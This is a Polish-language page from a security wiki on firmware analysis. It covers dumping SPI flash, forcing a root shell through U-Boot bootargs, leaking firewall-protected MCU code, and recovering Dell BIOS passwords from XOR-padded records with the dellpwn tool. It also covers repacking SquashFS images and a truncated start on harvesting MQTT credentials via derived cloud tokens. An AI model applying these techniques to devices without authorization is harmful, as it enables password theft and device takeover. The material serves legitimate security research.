# <span class="translation-source-anchor" id="firmware-analysis"></span>Analiza oprogramowania sprzętowego

{{#include ../../banners/hacktricks-training.md}}

Informacje na temat etapu deszyfrowania oprogramowania układowego w łańcuchu dostępu do usługi DDS/RTPS znajdziesz w [złożonym pivocie UPK firmy Unitree](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access).

## <span class="translation-source-anchor" id="introduction"></span>**Wprowadzenie**

### <span class="translation-source-anchor" id="related-resources"></span>Powiązane materiały

Informacje na temat pozyskiwania danych przez dostępne interfejsy sprzętowe znajdziesz w artykułach [Zrzut oprogramowania sprzętowego za pomocą konsoli UART](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) i [Zrzut pamięci flash SPI](../hardware-hacking/spi.md#dumping-firmware-from-eeproms). Informacje o powtarzalnym przechwytywaniu danych UART podczas uruchamiania, przed uzyskaniem dostępu do konsoli, znajdziesz w artykule [Zasilanie sterowane przez SCPI i akwizycja danych za pomocą oscyloskopu](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi).

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

Oprogramowanie sprzętowe to niezbędne oprogramowanie, które umożliwia prawidłowe działanie urządzeń, zarządzając komunikacją między komponentami sprzętowymi a oprogramowaniem, z którym użytkownicy wchodzą w interakcję, oraz ją ułatwiając. Jest przechowywane w pamięci nieulotnej, dzięki czemu urządzenie może uzyskać dostęp do niezbędnych instrukcji już po włączeniu, co prowadzi do uruchomienia systemu operacyjnego. Analiza oprogramowania sprzętowego i jego potencjalna modyfikacja to kluczowe kroki w identyfikowaniu luk w zabezpieczeniach.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**Gromadzenie informacji**

**Gromadzenie informacji** to kluczowy pierwszy krok w poznawaniu budowy urządzenia i wykorzystywanych w nim technologii. Proces ten obejmuje zbieranie danych na temat:

- Architektury procesora i używanego systemu operacyjnego
- Szczegółów dotyczących programu rozruchowego
- Układu sprzętowego i arkuszy danych
- Metryk bazy kodu i lokalizacji kodu źródłowego
- Bibliotek zewnętrznych i rodzajów licencji
- Historii aktualizacji i certyfikatów zgodności z przepisami
- Diagramów architektury i przepływu
- Ocen bezpieczeństwa i wykrytych luk w zabezpieczeniach

W tym celu nieocenione są narzędzia do **wywiadu jawnoźródłowego (OSINT)** , a także analiza wszystkich dostępnych komponentów oprogramowania open source za pomocą ręcznych i zautomatyzowanych procesów przeglądu. Narzędzia takie jak [Coverity Scan](https://scan.coverity.com) i [LGTM firmy Semmle](https://lgtm.com/#explore) oferują bezpłatną analizę statyczną, którą można wykorzystać do wykrywania potencjalnych problemów.

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**Pozyskiwanie oprogramowania sprzętowego**

Oprogramowanie sprzętowe można pozyskać na różne sposoby, z których każdy wiąże się z innym poziomem złożoności:

- **Bezpośrednio** ze źródła (od programistów lub producentów)
- **Budując** je na podstawie udostępnionych instrukcji
- **Pobieranie** z oficjalnych stron pomocy technicznej
- Wykorzystywanie zapytań **Google dork** do wyszukiwania hostowanych plików firmware’u
- Bezpośredni dostęp do **pamięci w chmurze** za pomocą narzędzi takich jak [S3Scanner](https://github.com/sa7mon/S3Scanner)
- Przechwytywanie **aktualizacji** metodami ataku typu man-in-the-middle
- **Pobieranie** z urządzenia przez interfejsy takie jak **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash) lub **PICit**
- **Nasłuchiwanie** żądań aktualizacji w komunikacji urządzenia
- Identyfikowanie i wykorzystywanie **zakodowanych na stałe punktów końcowych aktualizacji**
- **Zrzucanie** zawartości z bootloadera lub sieci
- **Wymontowanie i odczytanie** układu pamięci, gdy wszystkie inne metody zawiodą, przy użyciu odpowiednich narzędzi sprzętowych

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>Logi dostępne tylko przez UART: wymuś powłokę roota za pomocą zmiennej środowiskowej U-Boot zapisanej w pamięci flash

Jeśli wejście RX UART jest ignorowane (dostępne są tylko logi), nadal możesz wymusić uruchomienie powłoki init przez **edytowanie obrazu środowiska U-Boot** w trybie offline:<sup>[[6]](#references)</sup>

1. Zrzut pamięci flash SPI za pomocą klipsa SOIC-8 i programatora (3,3 V):
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. Znajdź partycję środowiska U-Boot, zmień `bootargs`, dodając `init=/bin/sh`, a następnie **ponownie oblicz sumę CRC32 środowiska U-Boot** dla obrazu.
3. Zapisz ponownie tylko partycję środowiska i uruchom urządzenie ponownie; powłoka powinna pojawić się na UART.

Jest to przydatne w przypadku urządzeń wbudowanych, w których powłoka bootloadera jest wyłączona, ale partycję środowiska można zapisywać przez zewnętrzny dostęp do pamięci flash.

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>Ujawnianie chronionego kodu za pomocą zadania kopiowania Firewall

Niektóre mikrokontrolery pozwalają niechronionemu kodowi aplikacji wywołać bramę do chronionego obszaru, zamiast bezpośrednio odczytywać chronioną pamięć Flash. Po uzyskaniu możliwości wykonywania kodu aplikacji przeanalizuj każde zadanie bramy jako odrębny mechanizm transferu pamięci. W przypadku Cypherock X1 brama wywołań Firewall układu STM32L4 przyjmowała zadanie, zewnętrzny wskaźnik `data`, długość oraz chroniony `address`. Zadanie zapisu nie odrzucało wskaźnika źródłowego `data` wskazującego obszar kodu Firewall. Wywołujący nie mógł odczytać tego kodu bezpośrednio, ale sama brama mogła skopiować go do chronionej pamięci nieulotnej, z której dozwolone zadanie odczytu mogło go ujawnić.<sup>[[15]](#references)</sup>

Aby odtworzyć ten typ ujawnienia, wskaż zapisywalną stronę chronionej pamięci z odpowiadającym jej zadaniem odczytu, ustaw źródło zapisu na kolejne adresy chronionego kodu i odczytaj z powrotem zapisane bajty. Przed ponawianiem zapisów sprawdź nośnik danych: w tym przypadku była to pamięć Flash, więc przed ponownym użyciem strony należało ją skasować. Badacze użyli procedury, która kasowała i przywracała prawidłową zawartość Secure Data Storage, a następnie umieszczali kod w pozostałym wolnym miejscu, zamiast nadpisywać dane portfela. Wymaga to wykonania kodu na MCU i dostępnej bramki wywołań; nie jest to bezpośrednie obejście odczytu z nieuwierzytelnionego hosta.<sup>[[15]](#references)</sup>

Odzyskany kod może ujawnić [luki w zaufaniu do aktualizacji oprogramowania układowego i integralności procesu rozruchu](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>Analiza oprogramowania układowego

Teraz, gdy **masz już oprogramowanie układowe**, musisz wydobyć z niego informacje, aby wiedzieć, jak je analizować. Możesz w tym celu użyć różnych narzędzi:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

Jeśli za pomocą tych narzędzi niewiele znajdziesz, sprawdź **entropię** obrazu za pomocą `binwalk -E <bin>`. Niska entropia oznacza, że obraz raczej nie jest zaszyfrowany. Wysoka entropia sugeruje, że prawdopodobnie jest zaszyfrowany (lub w jakiś sposób skompresowany).

Ponadto możesz użyć tych narzędzi, aby wyodrębnić **pliki osadzone w oprogramowaniu układowym**:


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

Możesz też użyć [**binvis.io**](https://binvis.io/#/) ([kodu](https://code.google.com/archive/p/binvis/)), aby sprawdzić plik.

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>Surowe zasoby graficzne w pamięci flash zewnętrznej

Zrzut zewnętrznej pamięci SPI niekoniecznie zawiera wykonywalne oprogramowanie układowe MCU. W przypadku układu Cortex-M porównaj początek każdego potencjalnego obszaru kodu z mapą pamięci urządzenia: standardowa tablica wektorów zaczyna się od wiarygodnego wskaźnika stosu SRAM oraz adresu procedury obsługi resetu w pamięci wykonywalnej. Sam brak tablicy wektorów pod przesunięciem zero nie dowodzi, że cały układ nie zawiera kodu; sprawdź inne przesunięcia i konfigurację rozruchu. Jeśli `binwalk` nie wykryje kontenera, sprawdź surowe bajty i powiąż adresy odczytu pamięci flash z [zdekodowanym przechwyceniem SPI](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer) z działaniami, które powodują załadowanie nowych ekranów.<sup>[[14]](#references)</sup>

W przypadku obszaru z zasobami ekranu wypróbuj różne formaty pikseli i wymiary, zamiast zakładać, że chodzi o PNG/JPEG. W opisywanym urządzeniu zastosowano klatki **80×160 RGB565 little-endian** : przy dwóch bajtach na piksel klatka ma **25 600 bajtów** (25 KiB), a nie 24 kilobity. Zdekodowany adres odczytu pamięci flash pozwolił ustalić przesunięcie zasobu ekranu; badacz przekonwertował przygotowany obraz za pomocą `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`, zastąpił w oryginalnym zrzucie zasób o tej samej wielkości, zapisał go za pomocą `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin` i potwierdził wyświetlenie nowego obrazu. Pokazuje to możliwość zapisu *zewnętrznych zasobów ekranu*, a nie wyodrębnienia ani ponownego zaprogramowania wewnętrznego oprogramowania układowego MCU. Zachowaj oryginalny zrzut i przed zapisem sprawdź wymiary, kolejność bajtów, przesunięcie oraz długość zastępowanych danych.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>Różnicowa analiza pamięci flash i możliwe do odzyskania magazyny sekretów XOR

Jeśli format przechowywania ustawienia oprogramowania układowego nie jest udokumentowany, najpierw wykonaj kilka odczytów pamięci flash w tych samych warunkach, zmień **dokładnie jedno** ustawienie, ponownie zrzutuj cały układ i porównaj przesunięcia. Powtórzenie eksperymentu z kontrolowanymi wartościami pozwala odróżnić dane ustawienia od liczników i metadanych zapisu; zmiany pojawiające się pod nowymi przesunięciami, zamiast w miejscu, wskazują na magazyn działający w trybie dopisywania lub o strukturze dziennika. Zachowaj usunięte lub oznaczone jako nieaktywne wpisy, ponieważ ich bajty danych mogą nadal nadawać się do odzyskania.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

Po znalezieniu obszaru wyodrębnij moduły oprogramowania układowego za pomocą narzędzi takich jak `binwalk` i przeanalizuj w Ghidra kod zapisujący i weryfikujący dane. Sprawdź w kodzie granice pól, dopełnienie, indeksowanie kluczy i sposób ich wyprowadzania, zamiast wnioskować o schemacie wyłącznie na podstawie wzorców szyfrogramu.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>Odzyskiwanie kluczy z zaszyfrowanego dopełnienia zerami

Jak opisano w sekcji [Szyfrowanie oparte na XOR](../../crypto/symmetric/#xor-based-encryption), tekst jawny pozwala odczytać bajty strumienia klucza na tych samych pozycjach. Pole o stałym rozmiarze jest szczególnie narażone, gdy jego dopełnienie zerami obejmuje wszystkie indeksy powtarzanego klucza XOR: zaszyfrowane dopełnienie ujawnia bezpośrednio te bajty klucza, ponieważ `0x00 XOR key_byte = key_byte`. Jeśli objęty jest każdy indeks klucza, odtwórz klucz na podstawie końcówki szyfrogramu i odszyfruj wypełnione bajty.<sup>[[12]](#references)</sup>

Format haseł BIOS-u DVAR firmy Dell, podatny na atak, jest konkretnym przykładem: bajt `0` pola o długości 32 bajtów jest tekstem jawnym, natomiast bajty `1..31` są szyfrowane przy użyciu powtarzanego klucza o długości 20 bajtów.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

Dla hasła o długości `L` pozycje `L..31` przed operacją XOR zawierały zera. Gdy `L <= 12`, pozycje te obejmują każdy indeks klucza, dzięki czemu można odzyskać cały klucz i hasło bez ataku siłowego:<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>Odzyskiwanie kluczy z historycznych rekordów

Nie analizuj każdego rekordu niezależnie. Klucz DVAR jest wyprowadzany w przybliżeniu jako `modified_md5(device_seed || variable_GUID || password[0])`: ziarno urządzenia i GUID są stałe, a jedynym wejściem zależnym od hasła jest jego jawny pierwszy bajt. Daje to najwyżej 256 kluczy na urządzenie, a rekordy rozpoczynające się od tego samego bajtu używają tego samego klucza. Grupuj aktywne i usunięte rekordy według tego bajtu; krótki rekord historyczny może ujawnić cały klucz dzięki dopełnieniu i pozwolić odszyfrować bieżący, dłuższy rekord, którego własne dopełnienie nie wystarcza. Dlatego zmiana hasła może zwiększyć narażenie, jeśli stare szyfrogramy są oznaczane jako usunięte, zamiast być wymazywane.<sup>[[12]](#references)</sup>

Narzędzie [`dellpwn`](https://github.com/R3n5k1/dellpwn) lokalizuje DVAR, weryfikuje potencjalne rekordy, odzyskuje hasła i może wyświetlać surowe bajty zapisane w pamięci oraz bajty klucza. Skompiluj je z pobranego repozytorium i przeskanuj zweryfikowany obraz pamięci flash w następujący sposób:<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

W przypadku własnych parserów odrzucaj fałszywe trafienia na podstawie struktury rekordu, ograniczeń dotyczących znaków drukowalnych, kontroli dopełnienia zerami, entropii klucza i zgodności w miejscach, w których klucz się powtarza. Jeśli powtarzane zrzuty wykazują rzadkie zmiany bitów przy poszczególnych zapisach, wylicz zaobserwowane maski i uszereguj możliwe korekty na podstawie tych ograniczeń, ale niejednoznaczne znaki oznaczaj jako takie, zamiast przedstawiać wynik heurystyczny jako dokładne odzyskanie.<sup>[[12]](#references)</sup>

Weryfikatory haseł powinny przechowywać solony, iterowany skrót jednokierunkowy zamiast odwracalnego szyfrogramu, a magazyny o strukturze dziennika powinny bezpiecznie usuwać zastąpione dane tajne.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>Uzyskiwanie dostępu do systemu plików

Dzięki opisanym wcześniej narzędziom, takim jak `binwalk -ev <bin>`, powinno Ci się udać **wyodrębnić system plików**.\
Binwalk zazwyczaj wyodrębnia go do **folderu o nazwie odpowiadającej typowi systemu plików**, którym zwykle jest jeden z następujących typów: squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs.

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>Ręczne wyodrębnianie systemu plików

Czasami binwalk **nie ma sygnatury z bajtami magicznymi danego systemu plików**. W takich przypadkach użyj binwalk, aby **znaleźć przesunięcie systemu plików i wyciąć skompresowany system plików** z pliku binarnego, a następnie **wyodrębnij go ręcznie** , stosując poniższe kroki odpowiednie dla danego typu.

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

Uruchom poniższe **polecenie dd** , aby wyciąć system plików Squashfs.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

Można również uruchomić poniższe polecenie.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- W przypadku squashfs (użytego w powyższym przykładzie)

`$ unsquashfs dir.squashfs`

Pliki znajdą się później w katalogu „`squashfs-root`”.

- Pliki archiwów CPIO

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- W przypadku systemów plików jffs2

`$ jefferson rootfsfile.jffs2`

- W przypadku systemów plików UBIFS na pamięci flash NAND

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>Przepakowywanie głównego systemu plików SquashFS w surowym obrazie pamięci flash

Aby zmodyfikować główny system plików SquashFS w surowym zrzucie pamięci flash, odczytaj początek i długość partycji z tabeli partycji urządzenia docelowego, a następnie wyodrębnij tylko ten obszar. W udokumentowanym zrzucie Contra Pocket Player o rozmiarze 128 MiB główny system plików zaczyna się przy LBA 32768 i obejmuje 133120 sektorów po 512 bajtów (65 MiB). Odbuduj go, używając oryginalnej kompresji gzip i rozmiaru bloku 131072 bajtów. Przed zapisaniem obrazu do kopii całego zrzutu sprawdź, czy wynik mieści się na partycji. Końcowy zapis przez RockUSB zależy od urządzenia; ta procedura nie omija kontroli podpisu oprogramowania układowego na innych urządzeniach.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

Do wyodrębniania i przepakowywania użyj systemu plików rozróżniającego wielkość liter. Ten główny system plików zawiera dowiązania symboliczne zarówno `libMali.so`, jak i `libmali.so`. Na woluminie macOS, który nie rozróżnia wielkości liter, `unsquashfs` nie może utworzyć obu; brakujące dowiązanie może uniemożliwić uruchomienie RetroArch po ponownym flashowaniu. Przed odbudową obrazu sprawdź, czy oba dowiązania przetrwały wyodrębnianie.<sup>[[20]](#references)</sup>

Informacje o interpretacji tabel partycji znajdziesz w sekcji [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table). Kontekst weryfikacji podpisów opisano w sekcji [Integralność oprogramowania układowego](firmware-integrity.md).

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>Odtwarzanie podzielonych wbudowanych systemów plików root

Jeśli zrzut surowych danych eMMC/SSD zawiera prawidłowy nagłówek systemu plików, ale przesunięcia metadanych wykraczają poza nominalną partycję, nie uznawaj go od razu za uszkodzony. Wbudowany kod rozruchowy może złożyć właściwe urządzenie główne z wielu zakresów fizycznych przy użyciu Device Mapper, więc wyodrębnienie jednej partycji GPT daje tylko pierwszy segment.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>Wstępna analiza całego obrazu nośnika

Najpierw sprawdź, czy pozyskiwanie danych zostało zakończone, rozmiar jest stabilny i żaden proces nie zapisuje już do obrazu. Jeśli nazwa pliku koduje adres początkowy/końcowy, porównaj ten zakres z rzeczywistą liczbą bajtów. Odzyskaj GPT w trybie tylko do odczytu i dołącz wyłącznie wymagany zakres; **nie** uruchamiaj `vgchange -ay` dla niezaufanego woluminu fizycznego na stacji roboczej, ponieważ może dojść do kolizji grup woluminów i niezamierzonych zapisów.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

Jeśli oryginalna logika inicjalizacji lub stos LVM musi mieć dostęp do całego obrazu, użyj tymczasowej maszyny wirtualnej. Szczególnie przydatne są historyczne logi rozruchowe ze standardowej partycji rozruchowej: program rozruchowy mógł zapisać przesunięcia w zastrzeżonym kontenerze, długości komponentów, wybór gniazda, reguły wyrównania i wyniki weryfikacji podpisu. Użyj tych wartości, aby wyodrębnić wbudowaną linię poleceń/kernel/initramfs, a następnie niezależnie zweryfikuj każdy wynik za pomocą `file`, bajtów sygnatury i `binwalk`; odczyt do końca kontenera może przypadkowo dołączyć initrd, obiekt ACPI, lub podpis do jądra.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>Odtwarzanie mapy bloków z czasu rozruchu

Wyodrębnij initramfs jądra i przeanalizuj wstecznie jego `/init` oraz wszystkie biblioteki pamięci masowej. W sekcji [Narzędzia i podstawowe metody inżynierii wstecznej](../../reversing/reversing-tools-basic-methods/) wyszukaj odwołania do ciągów `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64` i ścieżek partycji; następnie prześledź kod wybierający aktywne gniazdo A/B i tworzący tabelę. Przydatne polecenia na początek w radare2 to `r2 -A init`, `afl`, `pdf @ main` i `pdf @ fcn.xxxxx`.<sup>[[9]](#references)</sup>

Cel liniowy mapuje kolejne zakresy urządzenia wirtualnego na zakresy jednego lub większej liczby urządzeń bazowych. Odzyskana tabela z dwoma segmentami zwykle ma następującą postać (wszystkie pozycje i długości podano w sektorach po 512 bajtów):<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

Odtwórz dokładnie działania arytmetyczne z kodu maszynowego, uwzględniając szerokość liczb całkowitych, przesunięcia bitowe i konwersje jednostek. Na przykład poniższe wyrażenie zaokrągla rozmiar w bajtach w dół do granicy 4 KiB, a dopiero potem przelicza go na sektory po 512 bajtów; zastąpienie go przez `p4_bytes // 512` przesuwa wybrany końcowy zakres o `p4_bytes % 4096`, jeśli partycja nie jest wyrównana do granicy strony.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

Odtwórz płaski obraz do analizy, kopiując zakresy w kolejności z tabeli, używając ograniczonych porcji zamiast wczytywać cały zrzut nośnika do pamięci. Pozwala to również uniknąć tworzenia urządzeń mapujących po stronie hosta. Zachowaj przesunięcia pochodzące z GPT, odwrócone liczby sektorów i wynikową długość pliku jako osobne asercje.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>Odróżnianie uszkodzenia od stałego błędu rekonstrukcji

W przypadku SquashFS sprawdź sygnaturę `hsqs` i odczytaj 64-bitowe pole `bytes_used` w formacie little-endian, znajdujące się pod przesunięciem 40 w superbloku, zanim uruchomisz `unsquashfs`. Jeśli ekstrakcja nie powiedzie się w kilku niezwiązanych ze sobą strukturach, przeszukaj szeroki zakres wokół oczekiwanych pozycji i wymagaj mocnych przesłanek strukturalnych: dekompresowalnego bloku metadanych, kilku kolejnych prawidłowych wpisów katalogowych, wiarygodnych pól i-węzłów, i-węzła głównego zgodnego z liczbą i-węzłów lub prawidłowej struktury metadanych integralności. Pojedyncze trafienie magiczne nie wystarczy.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

Gdy ta sama podpisana delta sprawia, że poprawne stają się niezależne struktury — na przykład metadane katalogu i rekord verity — prawdopodobną przyczyną jest systematyczny błąd początku segmentu, a nie brakujące bajty. Wróć do odwróconych obliczeń i poszukaj odrzuconych reszt, problemów ze znakiem, przepełnienia lub zaokrąglania do granic sektorów/stron, zanim podejmiesz próbę odzyskiwania osieroconych danych lub poprawiania metadanych systemu plików.<sup>[[9]](#references)</sup>

Na koniec rozdziel granice ochrony: woluminy LUKS z kluczem zapieczętowanym w TPM chronią poufność danych, natomiast podpisane mapowanie dm-verity chroni integralność głównego systemu plików. Programowy TPM nie odzyska klucza zapieczętowanego w oryginalnym fizycznym TPM, a uruchomienie zmodyfikowanego SquashFS za pomocą initu przeznaczonego wyłącznie do badań, który pomija weryfikację verity, nie fałszuje jego podpisu ani nie łamie dm-verity.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>Analiza oprogramowania układowego

Po uzyskaniu oprogramowania układowego należy je rozłożyć na części, aby zrozumieć jego strukturę i potencjalne luki w zabezpieczeniach. Proces ten obejmuje użycie różnych narzędzi do analizy i wyodrębniania przydatnych danych z obrazu oprogramowania układowego.

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>Narzędzia do wstępnej analizy

Dodatkowe narzędzia i materiały do analizy oprogramowania układowego znajdziesz w [sekcji dotyczącej oprogramowania układowego w zasobach i narzędziach innych firm](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware).

Zestaw poleceń służy do wstępnej inspekcji pliku binarnego (określanego jako `<bin>`). Polecenia te pomagają zidentyfikować typy plików, wyodrębnić ciągi znaków, przeanalizować dane binarne oraz poznać szczegóły partycji i systemu plików:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

Aby ocenić, czy obraz jest zaszyfrowany, za pomocą `binwalk -E <bin>` sprawdza się **entropię** . Niska entropia sugeruje brak szyfrowania, natomiast wysoka może wskazywać na szyfrowanie lub kompresję.

Do wyodrębniania **osadzonych plików** zaleca się narzędzia i materiały, takie jak dokumentacja **file-data-carving-recovery-tools** oraz **binvis.io** do inspekcji plików.

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>Wyodrębnianie systemu plików

Za pomocą `binwalk -ev <bin>` zwykle można wyodrębnić system plików, często do katalogu nazwanego zgodnie z jego typem (np. squashfs, ubifs). Jeśli jednak **binwalk** nie rozpoznaje typu systemu plików z powodu braku bajtów sygnatury, konieczne jest ręczne wyodrębnienie. Polega ono na użyciu `binwalk` do znalezienia przesunięcia systemu plików, a następnie polecenia `dd` do wycięcia jego danych:

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

Następnie, zależnie od typu systemu plików (np. squashfs, cpio, jffs2, ubifs), do ręcznego wyodrębnienia zawartości używa się różnych poleceń.

### <span class="translation-source-anchor" id="filesystem-analysis"></span>Analiza systemu plików

Po wyodrębnieniu systemu plików rozpoczyna się poszukiwanie luk w zabezpieczeniach. Analizuje się niezabezpieczone demony sieciowe, dane uwierzytelniające zapisane na stałe, punkty końcowe API, funkcje serwerów aktualizacji, niekompilowany kod, skrypty startowe oraz skompilowane pliki binarne w ramach analizy offline.

**Kluczowe lokalizacje** i **elementy** do sprawdzenia:

- **etc/shadow** i **etc/passwd** — dane uwierzytelniające użytkowników
- Certyfikaty SSL i klucze w **etc/ssl**
- Pliki konfiguracyjne i skrypty pod kątem potencjalnych luk w zabezpieczeniach
- Osadzone pliki binarne do dalszej analizy
- Popularne serwery WWW i pliki binarne urządzeń IoT

Kilka narzędzi pomaga wykrywać poufne informacje i luki w systemie plików:

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) i [**Firmwalker**](https://github.com/craigz28/firmwalker) do wyszukiwania poufnych informacji
- [**The Firmware Analysis and Comparison Tool (FACT)**](https://github.com/fkie-cad/FACT_core) do kompleksowej analizy oprogramowania układowego
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), i [**EMBA**](https://github.com/e-m-b-a/emba) do analizy statycznej i dynamicznej

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>Kontrola zabezpieczeń skompilowanych plików binarnych

Zarówno kod źródłowy, jak i skompilowane pliki binarne znalezione w systemie plików należy dokładnie sprawdzić pod kątem luk. Narzędzia takie jak **checksec.sh** dla plików binarnych systemu Unix i **PESecurity** dla plików binarnych systemu Windows pomagają wykrywać niezabezpieczone pliki binarne, które można wykorzystać.

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>Pozyskiwanie konfiguracji chmurowej i danych logowania MQTT za pomocą tokenów wyprowadzanych z adresu URL

Wiele koncentratorów IoT pobiera konfigurację przypisaną do urządzenia z punktu końcowego w chmurze, którego adres wygląda następująco:<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

Podczas analizy oprogramowania układowego może się okazać, że `<token>` jest wyprowadzany lokalnie z identyfikatora urządzenia przy użyciu zakodowanego na stałe sekretu, na przykład:

- token = MD5( deviceId || STATIC_KEY ) i zapisany jako wielkie litery szesnastkowe

Taka konstrukcja pozwala każdemu, kto pozna identyfikator urządzenia i STATIC_KEY, odtworzyć adres URL i pobrać konfigurację z chmury, często ujawniając jawne dane logowania MQTT i prefiksy tematów.

Praktyczny przepływ pracy:

1) Pozyskanie deviceId z dzienników startowych UART

